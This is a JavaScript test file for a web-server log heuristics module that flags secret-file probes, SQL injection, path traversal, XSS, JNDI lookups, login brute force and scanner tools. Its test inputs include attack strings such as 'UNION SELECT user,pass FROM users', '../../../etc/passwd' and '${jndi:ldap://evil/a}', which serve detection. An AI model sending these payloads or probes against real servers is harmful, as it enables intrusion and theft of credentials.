import test from 'node:test';
import assert from 'node:assert/strict';
import { Heuristics, PROBE_PATTERNS, INJECTION_PATTERNS } from '../src/heuristics.js';
import { entry } from './helpers.js';

function label(list, value) {
  for (const [l, re] of list) if (re.test(value)) return l;
  return null;
}

test('probe patterns match common secret and backup probes', () => {
  assert.equal(label(PROBE_PATTERNS, '/.env'), '.env file');
  assert.equal(label(PROBE_PATTERNS, '/laravel/.env.backup'), '.env file');
  assert.equal(label(PROBE_PATTERNS, '/.git/config'), '.git / .svn metadata');
  assert.equal(label(PROBE_PATTERNS, '/wp-config.php.bak'), 'wp-config backup');
  assert.equal(label(PROBE_PATTERNS, '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php'), 'phpunit RCE');
  assert.equal(label(PROBE_PATTERNS, '/backup.sql.gz'), 'database / site backup');
  assert.equal(label(PROBE_PATTERNS, '/phpmyadmin/'), 'phpMyAdmin');
  // ordinary URLs stay clean
  for (const p of ['/', '/blog/environment-setup', '/assets/app.js', '/envelope', '/git-guide', '/db-design']) {
    assert.equal(label(PROBE_PATTERNS, p), null, p);
  }
});

test('injection patterns match decoded SQLi, traversal and XSS', () => {
  assert.equal(label(INJECTION_PATTERNS, "/item?id=1 UNION SELECT user,pass FROM users"), 'SQL injection');
  assert.equal(label(INJECTION_PATTERNS, "/item?id=1' or '1'='1"), 'SQL injection');
  assert.equal(label(INJECTION_PATTERNS, '/?file=../../../etc/passwd'), 'path traversal');
  assert.equal(label(INJECTION_PATTERNS, '/search?q=<script>alert(1)</script>'), 'XSS');
  assert.equal(label(INJECTION_PATTERNS, '/?x=${jndi:ldap://evil/a}'), 'remote code / template');
  assert.equal(label(INJECTION_PATTERNS, '/search?q=select a union for students'), null);
  assert.equal(label(INJECTION_PATTERNS, '/blog/how-to-select-from-where'), null);
});

test('brute force needs POSTs to a login endpoint above the threshold', () => {
  const h = new Heuristics({ bruteForceThreshold: 5 });
  for (let i = 0; i < 6; i++) h.add(entry({ ip: '192.0.2.50', method: 'POST', url: '/wp-login.php', status: 200 }));
  for (let i = 0; i < 4; i++) h.add(entry({ ip: '192.0.2.51', method: 'POST', url: '/xmlrpc.php' }));
  for (let i = 0; i < 9; i++) h.add(entry({ ip: '192.0.2.52', method: 'GET', url: '/wp-login.php' }));
  const r = h.result();
  assert.equal(r.bruteForce.flaggedIps, 1);
  assert.deepEqual(r.bruteForce.ips[0], { ip: '192.0.2.50', count: 6, targets: { '/wp-login.php': 6 } });
  assert.equal(r.flagged, true);
});

test('404 scanners, probes, injections and scanner agents are collected per IP', () => {
  const h = new Heuristics({ scan404Threshold: 3 });
  for (const url of ['/a', '/b', '/c', '/.env']) h.add(entry({ ip: '192.0.2.9', url, status: 404 }));
  h.add(entry({ ip: '192.0.2.9', url: '/.git/HEAD', status: 403 }));
  h.add(entry({ ip: '198.51.100.3', url: '/p?id=1%20UNION%20SELECT%201,2', status: 200 }));
  h.add(entry({ ip: '198.51.100.4', url: '/', ua: 'sqlmap/1.8#stable (https://sqlmap.org)' }));
  const r = h.result();
  assert.deepEqual(r.notFoundScanners.ips, [{ ip: '192.0.2.9', count: 4 }]);
  assert.equal(r.probes.requests, 2);
  assert.deepEqual(r.probes.patterns.map((p) => p.label).sort(), ['.env file', '.git / .svn metadata']);
  assert.equal(r.probes.ips[0].sample, '/.env');
  assert.equal(r.injections.requests, 1);
  assert.equal(r.injections.patterns[0].label, 'SQL injection');
  assert.equal(r.scannerAgents.tools[0].label, 'sqlmap');
  assert.match(r.note, /false positives/);
});

test('clean traffic is not flagged', () => {
  const h = new Heuristics();
  for (let i = 0; i < 100; i++) h.add(entry({ url: `/page/${i}` }));
  assert.equal(h.result().flagged, false);
});
